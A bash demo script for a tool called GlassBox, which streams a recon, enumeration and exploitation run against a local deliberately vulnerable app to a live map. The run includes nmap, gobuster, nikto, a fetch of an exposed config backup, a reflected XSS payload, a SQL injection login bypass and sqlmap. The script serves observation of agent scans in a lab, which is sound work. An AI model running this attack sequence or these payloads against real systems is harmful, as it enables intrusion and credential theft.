#!/usr/bin/env bash
# Observe a recon -> enumerate -> exploit scan of the local demo target INTO GlassBox.
# Each command is run by the `glassbox run` wrapper, which streams its output to the
# live map. GlassBox never decides what to run — this script (standing in for an agent)
# does. Open http://127.0.0.1:7000/ to watch it live.
#
# Prereqs:  glassbox serve   (in another terminal)   and   python3 vuln_app.py
# Usage:    ./demo_scan.sh [source-label]
set -u
URL="${GLASSBOX_URL:-http://127.0.0.1:7000}"
GB="python3 -m glassbox"
HERE="$(cd "$(dirname "$0")" && pwd)"
WL="$HERE/wordlist.txt"
T="http://127.0.0.1:8000"
SRC="${1:-script}"

SID="$($GB session --target "$T" --source "$SRC" --url "$URL")" || { echo "is 'glassbox serve' running?"; exit 1; }
echo "session $SID  ·  watch live at  $URL/"
run(){ local title="$1"; shift; $GB run --session "$SID" --url "$URL" --title "$title" -- "$@"; sleep 1.5; }

echo "== RECON =="
run "Fingerprint web stack" whatweb "$T"
run "Port & service scan"   nmap -sV -p 8000 127.0.0.1
run "Pull robots.txt"       curl -s "$T/robots.txt"

echo "== ENUMERATION =="
run "Directory brute-force" gobuster dir -u "$T" -w "$WL" -q -t 10
run "Loot exposed backup"   curl -s "$T/config.php.bak"
run "Web vuln scan"         nikto -host "$T" -maxtime 45s

echo "== EXPLOITATION =="
run "Reflected XSS probe"   curl -s "$T/search?q=<script>alert(1)</script>"
run "SQLi auth-bypass probe" curl -s -X POST "$T/login" --data "username=admin' OR '1'=1&password=x"
run "Confirm SQLi (sqlmap)" sqlmap -u "$T/login" --data "username=a&password=b" -p password \
    --technique=E --level=1 --risk=1 --batch --flush-session --ignore-code=401

echo "== DONE =="
